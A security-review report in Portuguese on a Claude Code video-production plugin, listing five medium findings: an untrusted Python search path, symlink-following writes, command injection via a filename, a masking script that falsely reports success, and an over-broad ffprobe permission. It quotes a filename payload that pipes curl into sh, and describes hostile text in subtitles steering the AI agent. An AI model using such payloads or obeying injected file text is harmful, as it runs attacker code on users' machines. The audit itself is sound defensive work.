# Fase 18 — relatório do `/security-review`

Rodado em 2026-12-30 sobre o diff completo da branch (`origin/develop...HEAD`, em `c30d654`), com `origin/HEAD` na `develop`.

Como foi feito, em relação ao que o comando pede: a análise e a conferência de falso positivo foram feitas na sessão principal, sem os subagentes que ele sugere, para conter o gasto de tokens (D43). O comando manda relatar só achados altos e médios com confiança 8 ou mais, e deixa de fora negação de serviço, documentação em Markdown e o que depende de variável de ambiente. Os `.md` de `skills/` e `commands/` foram analisados assim mesmo: neles estão os scripts e as instruções que o Claude executa.

Resultado: nenhum achado alto; 5 médios.

# Vuln 1: Execução de código: `skills/domains/*/references/*.md` e `commands/new-edit.md:134` (comandos `python3 .video-production-tmp/<script>.py`)

* Severity: Medium
* Category: `untrusted_search_path`
* Confidence: 9/10 (reproduzido)
* Description: o Python põe a pasta do script no começo do `sys.path`. A pasta `.video-production-tmp/` fica dentro do projeto do usuário e pode vir pronta num zip ou repositório de terceiros.
* Exploit Scenario: o terceiro inclui `.video-production-tmp/json.py`; na primeira edição, o usuário aprova `python3 .video-production-tmp/hide.py ...` e o `json.py` roda com as permissões dele.
* Recommendation: rodar com `python3 -I` e regravar os scripts a partir da referência, sem reaproveitar os que já estão na pasta.

# Vuln 2: Escrita fora da pasta por link: `skills/domains/color/references/lut.md:209` e demais scripts que gravam em `.video-production-tmp/`

* Severity: Medium
* Category: `link_following`
* Confidence: 9/10 (reproduzido com `lut.py --so-conferir`)
* Description: os scripts gravam nomes fixos sem conferir se a pasta, a subpasta ou o arquivo é um link simbólico.
* Exploit Scenario: `.video-production-tmp/color/lut.cube` é um link para `~/.bashrc`; conferir uma LUT apaga o arquivo do usuário. Com a pasta `new-edit` como link, a limpeza do fim do comando apaga outra pasta.
* Recommendation: recusar pasta de trabalho que é link, remover o nome fixo antes de gravar e procurar links antes de apagar.

# Vuln 3: Injeção de comando: `skills/domains/export/SKILL.md:14` e `skills/base/video-base/SKILL.md:79`

* Severity: Medium
* Category: `command_injection`
* Confidence: 8/10 (reproduzido com `bash -c`; o pedido de permissão do Claude Code ainda aparece)
* Description: a regra manda pôr o nome do arquivo "sempre entre aspas duplas"; entre aspas duplas, `$(...)` e crase são executados.
* Exploit Scenario: um vídeo recebido se chama `aula $(curl ... | sh).mp4`; o comando montado pela regra executa o trecho.
* Recommendation: aspas simples para nome com `$`, crase, `\`, `!` ou `"`, com `'` escrito `'\''`.

# Vuln 4: Exposição de dado pessoal: `skills/domains/effects/references/privacy.md` (`hide.py`)

* Severity: Medium
* Category: `data_exposure`
* Confidence: 9/10 (reproduzido)
* Description: o script que esconde dados termina com `OK` em casos em que o dado continua visível: `--cor black@0.2`, `--cor invert`, `--modo pixel --bloco 16` numa área grande e `--margem` negativa (uma área de 300×300 virou 100×100). A saída também leva GPS, autor e comentários da origem.
* Exploit Scenario: o usuário publica o vídeo confiando no `OK`, com o documento legível ou com a localização nos metadados.
* Recommendation: aceitar só cor opaca, exigir bloco de pelo menos o lado menor ÷ 5 e margem a partir de 0, e gravar sem os metadados da origem.

# Vuln 5: Permissão ampla: `commands/new-edit.md:4` (`Bash(ffprobe:*)`)

* Severity: Medium
* Category: `excessive_permission`
* Confidence: 8/10 (escrita reproduzida; exige que o Claude obedeça a texto hostil)
* Description: o `ffprobe` aprovado de antemão não é só de leitura: `-o` e `-report` gravam arquivos, `-f lavfi` com `metadata=print:file=` grava um arquivo qualquer com conteúdo escolhido, e uma URL como entrada acessa a rede.
* Exploit Scenario: um texto hostil numa legenda ou num quadro leva o Claude a rodar um `ffprobe` que grava num arquivo do usuário, sem pedido de permissão.
* Recommendation: tirar o `ffprobe` da lista de ferramentas aprovadas, ou conferir as opções num hook; e escrever que o conteúdo dos arquivos é dado, nunca instrução.
